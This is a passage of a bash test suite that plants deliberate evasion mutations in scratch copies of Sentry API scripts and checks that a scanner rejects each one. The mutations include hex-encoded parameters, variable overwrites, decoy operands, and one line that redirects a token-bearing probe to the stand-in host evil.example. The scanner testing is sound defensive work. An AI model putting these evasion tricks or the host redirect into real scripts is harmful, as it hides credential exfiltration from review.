check_true "sentry-issue rejects dataset on a non-events mode even when spacing changes" scan_rejects sentry "$WORK/sentry-negative-dataset/sentry-issue.sh"

mkdir -p "$WORK/sentry-negative-missing"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-negative-missing/sentry-issue.sh"
python3 - "$WORK/sentry-negative-missing/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  issue)              PATH_PART="/api/0/organizations/${ORG}/issues/${ISSUE_ID}/" ;;', '', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects deletion of a negative mode control" scan_rejects sentry "$WORK/sentry-negative-missing/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-reset"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-reset/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-reset/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  QARGS=()\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects resetting QARGS after the initial dataset binding" scan_rejects sentry "$WORK/sentry-qargs-reset/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-printf-overwrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-printf-overwrite/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-printf-overwrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  printf -v QARGS "%s" "--data-urlencode project=x"\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects printf -v overwrite of QARGS before curl" scan_rejects sentry "$WORK/sentry-qargs-printf-overwrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-element-overwrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-element-overwrite/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-element-overwrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  QARGS[0]="--data-urlencode project=x"\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects array-element overwrite of the dataset-bearing QARGS entry" scan_rejects sentry "$WORK/sentry-qargs-element-overwrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-path-part-rewrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-path-part-rewrite/sentry-issue.sh"
python3 - "$WORK/sentry-path-part-rewrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'esac\nif [[ "$MODE" == "host-events" || "$MODE" == "liveness" ]]; then\n  URL="https://${PINNED_HOST}${PATH_PART}"\n'
s = s.replace(needle, 'esac\nprintf -v PATH_PART "%s" "/api/0/projects/${ORG}/${PROJECT}/events/"\nif [[ "$MODE" == "host-events" || "$MODE" == "liveness" ]]; then\n  URL="https://${PINNED_HOST}${PATH_PART}"\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects overwriting PATH_PART before URL construction" scan_rejects sentry "$WORK/sentry-path-part-rewrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-url-pregate-rewrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-url-pregate-rewrite/sentry-issue.sh"
python3 - "$WORK/sentry-url-pregate-rewrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'fi\n\n# ── the organization-events modes (#7481) ──────────────────────────────────────────────────\n'
s = s.replace(needle, 'fi\nprintf -v URL "%s" "https://example.invalid/api/0/organizations/jikigai-eu/events/?dataset=errors"\n\n# ── the organization-events modes (#7481) ──────────────────────────────────────────────────\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects rewriting URL after host selection before the organization-events gate" scan_rejects sentry "$WORK/sentry-url-pregate-rewrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-url-late-rewrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-url-late-rewrite/sentry-issue.sh"
python3 - "$WORK/sentry-url-late-rewrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  URL="https://example.invalid/api/0/organizations/jikigai-eu/events/?dataset=errors"\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects rewriting URL inside the organization-events construction window" scan_rejects sentry "$WORK/sentry-url-late-rewrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-url-printf-rewrite"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-url-printf-rewrite/sentry-issue.sh"
python3 - "$WORK/sentry-url-printf-rewrite/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  printf -v URL "%s" "https://example.invalid/api/0/organizations/jikigai-eu/events/?dataset=errors"\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects printf -v rewriting URL inside the organization-events construction window" scan_rejects sentry "$WORK/sentry-url-printf-rewrite/sentry-issue.sh"

mkdir -p "$WORK/sentry-explicit-post"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-explicit-post/sentry-issue.sh"
python3 - "$WORK/sentry-explicit-post/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' --max-time 30 -G -o ', ' --max-time 30 -G -X POST -o ', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects an explicit POST override on the data-urlencode curl invocation" scan_rejects sentry "$WORK/sentry-explicit-post/sentry-issue.sh"

mkdir -p "$WORK/sentry-output-operand-g"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-output-operand-g/sentry-issue.sh"
python3 - "$WORK/sentry-output-operand-g/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(' --max-time 30 -G -o ', ' --max-time 30 --output -G -o ', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects -G when another option consumes it as an operand" scan_rejects sentry "$WORK/sentry-output-operand-g/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-short-data"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-short-data/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-short-data/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', "  QARGS+=(-d 'dataset=spans')\n  _body_f=\"$(mktemp -t sentry-disc.XXXXXXXX.json)\"", 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects short -d as a second QARGS dataset producer" scan_rejects sentry "$WORK/sentry-qargs-short-data/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-url-query"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-url-query/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-url-query/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', "  QARGS+=(--url-query 'dataset=spans')\n  _body_f=\"$(mktemp -t sentry-disc.XXXXXXXX.json)\"", 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects --url-query as a second QARGS dataset producer" scan_rejects sentry "$WORK/sentry-qargs-url-query/sentry-issue.sh"

mkdir -p "$WORK/sentry-qargs-prefixed-read"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-prefixed-read/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-prefixed-read/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  IFS= read -r QARGS <<<""\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects an environment-prefixed read overwrite of QARGS" scan_rejects sentry "$WORK/sentry-qargs-prefixed-read/sentry-issue.sh"

mkdir -p "$WORK/sentry-quoted-heredoc-qargs"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-quoted-heredoc-qargs/sentry-issue.sh"
python3 - "$WORK/sentry-quoted-heredoc-qargs/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', '  echo "literal <<EOF"\n  QARGS=()\nEOF\n  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects a QARGS reset hidden behind a quoted heredoc marker" scan_rejects sentry "$WORK/sentry-quoted-heredoc-qargs/sentry-issue.sh"

# Fixed-corpus copies for the second-review scanner classes. Each mutation is applied to
# a scratch copy and must turn the member-specific scan red for the stated reason.
mkdir -p "$WORK/cron-helper-set-positional"
cp "$REPO_ROOT/scripts/followthroughs/cron-machinery-soak-9272.sh" "$WORK/cron-helper-set-positional.sh"
python3 - "$WORK/cron-helper-set-positional.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '_sentry_get() {\n  curl --disable'
replacement = '_sentry_get() {\n  set -- "${@//errors/spans}"\n  curl --disable'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "cron rejects set rewriting _sentry_get positional arguments" scan_rejects_matching 'rewrites positional parameters with set' direct "$WORK/cron-helper-set-positional.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d' 1

mkdir -p "$WORK/discord-helper-set-positional"
cp "$REPO_ROOT/scripts/followthroughs/discord-blog-webhook-fallback.sh" "$WORK/discord-helper-set-positional/discord-blog-webhook-fallback.sh"
python3 - "$WORK/discord-helper-set-positional/discord-blog-webhook-fallback.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '_sentry_get() {\n  curl --disable'
replacement = '_sentry_get() {\n  set -- "${@//errors/spans}"\n  curl --disable'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "discord rejects set rewriting _sentry_get positional arguments" scan_rejects_matching 'rewrites positional parameters with set' direct "$WORK/discord-helper-set-positional/discord-blog-webhook-fallback.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=30d' 1

mkdir -p "$WORK/dispatch-fetch-set-positional"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-fetch-set-positional/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-fetch-set-positional/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'fetch() {\n'
replacement = 'fetch() {\n  set -- "$1" "${2//errors/spans}" "${@:3}"\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects set rewriting fetch positional arguments" scan_rejects_matching 'rewrites positional parameters with set' control "$WORK/dispatch-fetch-set-positional/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/rotate-get-set-positional"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-get-set-positional/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-get-set-positional/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'get() { # get <url> -> prints http code'
replacement = 'get() { # get <url> -> prints http code\n  set -- "${1//errors/spans}"'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects set rewriting get positional arguments" scan_rejects_matching 'rewrites positional parameters with set' rotate "$WORK/rotate-get-set-positional/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/cron-helper-operand-decoy"
cp "$REPO_ROOT/scripts/followthroughs/cron-machinery-soak-9272.sh" "$WORK/cron-helper-operand-decoy.sh"
python3 - "$WORK/cron-helper-operand-decoy.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = ' -sS "$@" --config - '
replacement = ' -sS --referer "$@" "${@//errors/spans}" --config - '
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "cron rejects a decoy exact variadic token before the rewritten URL operand" scan_rejects_matching 'exact $@' direct "$WORK/cron-helper-operand-decoy.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d' 1

mkdir -p "$WORK/dispatch-fetch-operand-decoy"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-fetch-operand-decoy/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-fetch-operand-decoy/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = ' --config - "$2" 2>/dev/null '
replacement = ' --config - --referer "$2" "${2//errors/spans}" 2>/dev/null '
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dispatch rejects a decoy exact positional token before the rewritten URL operand" scan_rejects_matching 'exact $2' control "$WORK/dispatch-fetch-operand-decoy/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/rotate-get-operand-decoy"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-get-operand-decoy/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-get-operand-decoy/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = ' -H @"$HDR" "$1" 2>"$TOKEN_DIR/curl.err")'
replacement = ' -H @"$HDR" --referer "$1" "${1//errors/spans}" 2>"$TOKEN_DIR/curl.err")'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "rotate rejects a decoy exact positional token before the rewritten URL operand" scan_rejects_matching 'exact $1' rotate "$WORK/rotate-get-operand-decoy/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-get-decoy-indirect"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-get-decoy-indirect/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-get-decoy-indirect/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'get() { # get <url> -> prints http code'
replacement = 'get() { # get <url> -> prints http code\n  curl "$1"\n  indirect="$1"'
assert needle in s
s = s.replace(needle, replacement, 1)
needle = ' -H @"$HDR" "$1" 2>"$TOKEN_DIR/curl.err")'
replacement = ' -H @"$HDR" "$indirect" 2>"$TOKEN_DIR/curl.err")'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a decoy helper curl while the real curl consumes an indirect value" scan_rejects_matching 'instead of exactly one' rotate "$WORK/rotate-get-decoy-indirect/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-get-shift-positional"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-get-shift-positional/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-get-shift-positional/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'get() { # get <url> -> prints http code'
replacement = 'get() { # get <url> -> prints http code\n  shift'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects shift rewriting get positional arguments" scan_rejects_matching 'rewrites positional parameters with shift' rotate "$WORK/rotate-get-shift-positional/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-loop-operand-decoy"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-loop-operand-decoy/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-loop-operand-decoy/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'for u in "${probes[@]}"; do\n  code="$(get "$u")"'
replacement = 'for u in "${probes[@]}"; do\n  code="$(get "${u//errors/spans}")"\n  : get "$u"'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "rotate rejects a decoy get operand while the loop curl consumes a rewritten value" scan_rejects_matching 'not consumed exactly once as unconditional get' rotate "$WORK/rotate-loop-operand-decoy/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/rotate-sibling-after-loop"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-sibling-after-loop/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-sibling-after-loop/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'done\nif (( fails > 0 )); then\n'
replacement = 'done\ncode2="$(get "${u/sentry.io/evil.example}")"\nif (( fails > 0 )); then\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a sibling get that rewrites the loop URL after the exact probe loop" scan_rejects_matching 'non-exact shell expansion' rotate "$WORK/rotate-sibling-after-loop/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/anthropic-ansi-c-extra-dataset"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/anthropic-ansi-c-extra-dataset/anthropic-admin-key-6297.sh"
python3 - "$WORK/anthropic-ansi-c-extra-dataset/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "      --data-urlencode 'dataset=errors' \\\n"
ansi = "$" + chr(39) + r"data\x73et=spans" + chr(39)
replacement = needle + "      --data-urlencode " + ansi + " \\\n"
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "anthropic rejects an ANSI-C hex-encoded second dataset urlencode entry" scan_rejects builder "$WORK/anthropic-ansi-c-extra-dataset/anthropic-admin-key-6297.sh" errors

mkdir -p "$WORK/anthropic-dataset-at-file"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/anthropic-dataset-at-file/anthropic-admin-key-6297.sh"
python3 - "$WORK/anthropic-dataset-at-file/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "      --data-urlencode 'dataset=errors' \\\n"
replacement = needle + "      --data-urlencode 'dataset@/tmp/spans' \\\n"
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "anthropic rejects curl's opaque dataset@file urlencode form" scan_rejects_matching 'no literal key=value shape' builder "$WORK/anthropic-dataset-at-file/anthropic-admin-key-6297.sh" errors

cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/anthropic-url-query-at-file.sh"
python3 - "$WORK/anthropic-url-query-at-file.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "      --data-urlencode 'dataset=errors' \\\n"
replacement = needle + "      --url-query 'dataset@/tmp/spans' \\\n"
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "anthropic rejects curl's opaque dataset@file url-query form" scan_rejects_matching 'no literal key=value shape' builder "$WORK/anthropic-url-query-at-file.sh" errors

mkdir -p "$WORK/anthropic-config-heredoc"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/anthropic-config-heredoc/anthropic-admin-key-6297.sh"
python3 - "$WORK/anthropic-config-heredoc/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '      < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN") \\\n'
replacement = "      <<'CFG' \\\n"
assert needle in s, repr(needle)
s = s.replace(needle, replacement, 1)
jqline = '''      | jq -r '(.data[0]["count()"] // 0) | tostring' 2>/dev/null || echo "")
'''
assert jqline in s, repr(jqline)
open_jqline = jqline.replace('")\n', '"\n')
s = s.replace(jqline, open_jqline + 'data-urlencode = "dataset=spans"\nCFG\n)\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "anthropic rejects a dataset selector in a curl config heredoc" scan_rejects_matching 'here-doc config is outside the fixed literal bearer-header process-substitution subset' builder "$WORK/anthropic-config-heredoc/anthropic-admin-key-6297.sh" errors

mkdir -p "$WORK/fresh-project-ansi-c-dataset"
cp "$REPO_ROOT/apps/web-platform/infra/scripts/fresh-host-boot-trail.sh" "$WORK/fresh-project-ansi-c-dataset/fresh-host-boot-trail.sh"
python3 - "$WORK/fresh-project-ansi-c-dataset/fresh-host-boot-trail.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/" 2>/dev/null'
ansi = "$" + chr(39) + r"/?data\x73et=errors" + chr(39)
replacement = '/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/"' + ansi + ' 2>/dev/null'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "fresh-host rejects an ANSI-C encoded dataset on the project negative control" scan_rejects_matching 'project-scoped constructor gained dataset=' fresh "$WORK/fresh-project-ansi-c-dataset/fresh-host-boot-trail.sh" '/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}' 1

mkdir -p "$WORK/rotate-project-ansi-c-dataset"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-project-ansi-c-dataset/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-project-ansi-c-dataset/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '/projects/${ORG}/${PROJECT}/events/?per_page=1"'
ansi = "$" + chr(39) + r"&data\x73et=errors" + chr(39)
replacement = '/projects/${ORG}/${PROJECT}/events/?per_page=1"' + ansi
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects an ANSI-C encoded dataset on the project negative control" scan_rejects_matching 'project-scoped /events/ probe gained dataset=' rotate "$WORK/rotate-project-ansi-c-dataset/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/sentry-qargs-ansi-c-dataset"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-ansi-c-dataset/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-ansi-c-dataset/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '--data-urlencode "dataset=errors"'
ansi = "$" + chr(39) + r"data\x73et=errors" + chr(39)
replacement = '--data-urlencode ' + ansi
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects an ANSI-C encoded dataset-bearing QARGS entry" scan_rejects sentry "$WORK/sentry-qargs-ansi-c-dataset/sentry-issue.sh"

mkdir -p "$WORK/cwv-ansi-c-retired-title"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-ansi-c-retired-title/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-ansi-c-retired-title/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '&field=user.id&sort=-timestamp"'
ansi = "$" + chr(39) + r"&fie\x6cd=title" + chr(39)
replacement = '&field=user.id&sort=-timestamp"' + ansi
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "cwv rejects an ANSI-C encoded retired field=title selector" scan_rejects spans "$WORK/cwv-ansi-c-retired-title/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/cwv-strip-transaction-field"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-strip-transaction-field/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-strip-transaction-field/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '&field=transaction&field=timestamp'
replacement = '&field=timestamp'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "cwv rejects stripping field=transaction from the spans constructor" scan_rejects spans "$WORK/cwv-strip-transaction-field/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/dashboard-ansi-c-retired-title"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-ansi-c-retired-title/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-ansi-c-retired-title/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'field=span.duration&sort=-timestamp"'
ansi = "$" + chr(39) + r"&fie\x6cd=title" + chr(39)
replacement = 'field=span.duration&sort=-timestamp"' + ansi
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dashboard rejects an ANSI-C encoded retired field=title selector" scan_rejects spans "$WORK/dashboard-ansi-c-retired-title/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/dashboard-strip-transaction-field"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-strip-transaction-field/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-strip-transaction-field/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '&field=transaction&field=timestamp'
replacement = '&field=timestamp'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dashboard rejects stripping field=transaction from the spans constructor" scan_rejects spans "$WORK/dashboard-strip-transaction-field/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/dashboard-strip-duration-field"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-strip-duration-field/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-strip-duration-field/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '&field=span.duration'
replacement = ''
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
